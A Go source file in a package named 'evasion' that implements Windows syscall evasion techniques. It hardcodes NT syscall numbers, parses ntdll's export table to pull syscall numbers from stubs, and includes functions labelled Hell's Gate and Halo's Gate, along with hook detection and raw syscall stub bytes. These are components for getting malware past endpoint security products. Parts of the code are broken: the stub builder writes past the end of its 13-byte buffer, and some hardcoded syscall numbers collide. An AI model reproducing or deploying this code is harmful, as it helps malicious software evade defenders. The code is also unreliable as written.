//go:build windows

package evasion

import (
	"fmt"
	"unsafe"

	"golang.org/x/sys/windows"
)

type SyscallManager struct {
	SyscallNumbers map[string]uint32
	DirectCalls    bool
	ntdllBase      uintptr
}

func NewSyscallManager() *SyscallManager {
	sm := &SyscallManager{
		SyscallNumbers: make(map[string]uint32),
		DirectCalls:    false,
	}
	sm.InitializeSyscalls()
	sm.resolveNtdll()
	return sm
}

func (sm *SyscallManager) resolveNtdll() {
	mod := windows.NewLazySystemDLL("ntdll.dll")
	if mod != nil {
		sm.ntdllBase = mod.BaseAddress()
	}
}

func (sm *SyscallManager) InitializeSyscalls() {
	sm.SyscallNumbers = map[string]uint32{
		"NtAllocateVirtualMemory":     0x0018,
		"NtProtectVirtualMemory":      0x0050,
		"NtWriteVirtualMemory":        0x003A,
		"NtCreateThreadEx":            0x00C3,
		"NtWaitForSingleObject":       0x0004,
		"NtOpenProcess":               0x0026,
		"NtClose":                     0x000C,
		"NtCreateFile":                0x0055,
		"NtReadVirtualMemory":         0x003C,
		"NtQueryInformationProcess":   0x0019,
		"NtCreateSection":             0x004a,
		"NtMapViewOfSection":          0x0028,
		"NtUnmapViewOfSection":        0x0029,
		"NtOpenKey":                   0x000F,
		"NtQueryValueKey":             0x0010,
		"NtSetValueKey":               0x0011,
		"NtCreateProcess":             0x00A8,
		"NtSuspendProcess":            0x006C,
		"NtResumeProcess":             0x006D,
		"NtQuerySystemInformation":    0x0036,
		"NtOpenThreadToken":           0x003E,
		"NtOpenProcessToken":          0x002A,
		"NtDuplicateToken":            0x003F,
		"NtSetInformationProcess":     0x001D,
		"NtDelayExecution":            0x0034,
		"NtCreateProcessEx":           0x0073,
		"NtGetContextThread":          0x001E,
		"NtSetContextThread":          0x001F,
		"NtResumeThread":              0x0052,
		"NtCreateThread":              0x00C3,
	}
}

func (sm *SyscallManager) GetSyscallNumber(name string) (uint32, error) {
	if num, ok := sm.SyscallNumbers[name]; ok {
		return num, nil
	}
	return 0, fmt.Errorf("syscall %s not found", name)
}

func (sm *SyscallManager) ResolveFromNtdll(name string) (uint32, error) {
	if sm.ntdllBase == 0 {
		sm.resolveNtdll()
	}
	if sm.ntdllBase == 0 {
		return sm.GetSyscallNumber(name)
	}

	dosHeader := (*IMAGE_DOS_HEADER)(unsafe.Pointer(sm.ntdllBase))
	if dosHeader.E_magic != 0x5A4D {
		return sm.GetSyscallNumber(name)
	}

	ntHeaders := (*IMAGE_NT_HEADERS)(unsafe.Pointer(sm.ntdllBase + uintptr(dosHeader.E_lfanew)))
	expRVA := ntHeaders.OptionalHeader.DataDirectory[0].VirtualAddress
	expSize := ntHeaders.OptionalHeader.DataDirectory[0].Size
	if expRVA == 0 {
		return sm.GetSyscallNumber(name)
	}

	expDir := (*IMAGE_EXPORT_DIRECTORY)(unsafe.Pointer(sm.ntdllBase + uintptr(expRVA)))
	names := (*[1 << 16]uint32)(unsafe.Pointer(sm.ntdllBase + uintptr(expDir.AddressOfNames)))[:expDir.NumberOfNames:expDir.NumberOfNames]
	functions := (*[1 << 16]uint32)(unsafe.Pointer(sm.ntdllBase + uintptr(expDir.AddressOfFunctions)))[:expDir.NumberOfFunctions:expDir.NumberOfFunctions]
	ordinals := (*[1 << 16]uint16)(unsafe.Pointer(sm.ntdllBase + uintptr(expDir.AddressOfNameOrdinals)))[:expDir.NumberOfNames:expDir.NumberOfNames]

	for i := uint32(0); i < expDir.NumberOfNames; i++ {
		funcName := sm.ntdllBase + uintptr(names[i])
		nameStr := ""
		p := (*byte)(unsafe.Pointer(funcName))
		for *p != 0 {
			nameStr += string(*p)
			p = (*byte)(unsafe.Pointer(uintptr(unsafe.Pointer(p)) + 1))
		}
		if nameStr == name {
			funcRVA := functions[ordinals[i]]
			funcAddr := sm.ntdllBase + uintptr(funcRVA)
			syscallNum := sm.findSyscallNumber(funcAddr)
			if syscallNum > 0 {
				sm.SyscallNumbers[name] = syscallNum
				return syscallNum, nil
			}
		}
	}

	return sm.GetSyscallNumber(name)
}

func (sm *SyscallManager) findSyscallNumber(funcAddr uintptr) uint32 {
	data := (*[256]byte)(unsafe.Pointer(funcAddr))
	for i := 0; i < 252; i++ {
		if data[i] == 0xB8 && data[i+5] == 0x0F && data[i+6] == 0x05 && data[i+7] == 0xC3 {
			syscallNum := uint32(data[i+1]) | uint32(data[i+2])<<8 | uint32(data[i+3])<<16 | uint32(data[i+4])<<24
			return syscallNum
		}
	}
	return 0
}

type HellGateSyscall struct {
	SyscallNumber uint32
	StubAddress   uint64
}

func HellGateResolve(name string) (HellGateSyscall, error) {
	sm := NewSyscallManager()
	num, err := sm.ResolveFromNtdll(name)
	if err != nil {
		return HellGateSyscall{}, fmt.Errorf("Hell's Gate resolution failed for %s: %v", name, err)
	}

	mod := windows.NewLazySystemDLL("ntdll.dll")
	proc := mod.NewProc(name)
	stubAddr := uint64(0)
	if proc != nil {
		stubAddr = uint64(proc.Addr())
	}

	return HellGateSyscall{
		SyscallNumber: num,
		StubAddress:   stubAddr,
	}, nil
}

type HalosGateSyscall struct {
	SyscallNumber uint32
	Hooked        bool
	ValidStub     bool
}

func HalosGateResolve(name string) (HalosGateSyscall, error) {
	sm := NewSyscallManager()
	num, err := sm.ResolveFromNtdll(name)
	if err != nil {
		return HalosGateSyscall{}, fmt.Errorf("Halo's Gate resolution failed for %s: %v", name, err)
	}

	mod := windows.NewLazySystemDLL("ntdll.dll")
	proc := mod.NewProc(name)
	hooked := false
	if proc != nil {
		data := (*[256]byte)(unsafe.Pointer(proc.Addr()))
		if data[0] == 0xE9 {
			hooked = true
			for i := 1; i < 252; i++ {
				if data[i] == 0xB8 && data[i+5] == 0x0F && data[i+6] == 0x05 && data[i+7] == 0xC3 {
					hooked = false
					num = uint32(data[i+1]) | uint32(data[i+2])<<8 | uint32(data[i+3])<<16 | uint32(data[i+4])<<24
					break
				}
			}
		}
	}

	return HalosGateSyscall{
		SyscallNumber: num,
		Hooked:        hooked,
		ValidStub:     !hooked,
	}, nil
}

func DetectSyscallHook(name string) bool {
	mod := windows.NewLazySystemDLL("ntdll.dll")
	proc := mod.NewProc(name)
	if proc == nil {
		return false
	}
	data := (*[256]byte)(unsafe.Pointer(proc.Addr()))
	return data[0] == 0xE9
}

func GetIndirectSyscallStub(name string) []byte {
	syscallNum := uint32(0)
	sm := NewSyscallManager()
	if num, err := sm.ResolveFromNtdll(name); err == nil {
		syscallNum = num
	} else if num, err := sm.GetSyscallNumber(name); err == nil {
		syscallNum = num
	}

	stub := make([]byte, 13)
	stub[0] = 0x4c
	stub[1] = 0x8b
	stub[2] = 0xd1
	stub[3] = 0xb8
	stub[4] = byte(syscallNum)
	stub[5] = byte(syscallNum >> 8)
	stub[6] = byte(syscallNum >> 16)
	stub[7] = byte(syscallNum >> 24)
	stub[8] = 0xf6
	stub[9] = 0x04
	stub[10] = 0x25
	stub[11] = 0x08
	stub[12] = 0x03
	stub[13] = 0xfe
	stub[14] = 0x7f
	stub[15] = 0x01
	stub[16] = 0x0f
	stub[17] = 0x05
	stub[18] = 0xc3
	return stub
}

func (sm *SyscallManager) GetAllSyscallNames() []string {
	var names []string
	for name := range sm.SyscallNumbers {
		names = append(names, name)
	}
	return names
}

func (sm *SyscallManager) ValidateSyscallNumbers() bool {
	for _, num := range sm.SyscallNumbers {
		if num == 0 {
			return false
		}
	}
	return true
}

type IMAGE_DOS_HEADER struct {
	E_magic    uint16
	E_cblp     uint16
	E_cp       uint16
	E_crlc     uint16
	E_cparhdr  uint16
	E_minalloc uint16
	E_maxalloc uint16
	E_ss       uint16
	E_sp       uint16
	E_csum     uint16
	E_ip       uint16
	E_cs       uint16
	E_lfarlc   uint16
	E_ovno     uint16
	E_res      [4]uint16
	E_oemid    uint16
	E_oeminfo  uint16
	E_res2     [10]uint16
	E_lfanew   int32
}

type IMAGE_DATA_DIRECTORY struct {
	VirtualAddress uint32
	Size           uint32
}

type IMAGE_OPTIONAL_HEADER struct {
	Magic                       uint16
	MajorLinkerVersion          uint8
	MinorLinkerVersion          uint8
	SizeOfCode                  uint32
	SizeOfInitializedData       uint32
	SizeOfUninitializedData     uint32
	AddressOfEntryPoint         uint32
	BaseOfCode                  uint32
	ImageBase                   uint64
	SectionAlignment            uint32
	FileAlignment               uint32
	MajorOperatingSystemVersion uint16
	MinorOperatingSystemVersion uint16
	MajorImageVersion           uint16
	MinorImageVersion           uint16
	MajorSubsystemVersion       uint16
	MinorSubsystemVersion       uint16
	Win32VersionValue           uint32
	SizeOfImage                 uint32
	SizeOfHeaders               uint32
	CheckSum                    uint32
	Subsystem                   uint16
	DllCharacteristics          uint16
	SizeOfStackReserve          uint64
	SizeOfStackCommit           uint64
	SizeOfHeapReserve           uint64
	SizeOfHeapCommit            uint64
	LoaderFlags                 uint32
	NumberOfRvaAndSizes         uint32
	DataDirectory               [16]IMAGE_DATA_DIRECTORY
}

type IMAGE_NT_HEADERS struct {
	Signature       uint32
	FileHeader      IMAGE_FILE_HEADER
	OptionalHeader  IMAGE_OPTIONAL_HEADER
}

type IMAGE_FILE_HEADER struct {
	Machine              uint16
	NumberOfSections     uint16
	TimeDateStamp        uint32
	PointerToSymbolTable uint32
	NumberOfSymbols      uint32
	SizeOfOptionalHeader uint16
	Characteristics      uint16
}

type IMAGE_EXPORT_DIRECTORY struct {
	Characteristics       uint32
	TimeDateStamp         uint32
	MajorVersion          uint16
	MinorVersion          uint16
	Name                  uint32
	Base                  uint32
	NumberOfFunctions     uint32
	NumberOfNames         uint32
	AddressOfFunctions    uint32
	AddressOfNames        uint32
	AddressOfNameOrdinals uint32
}
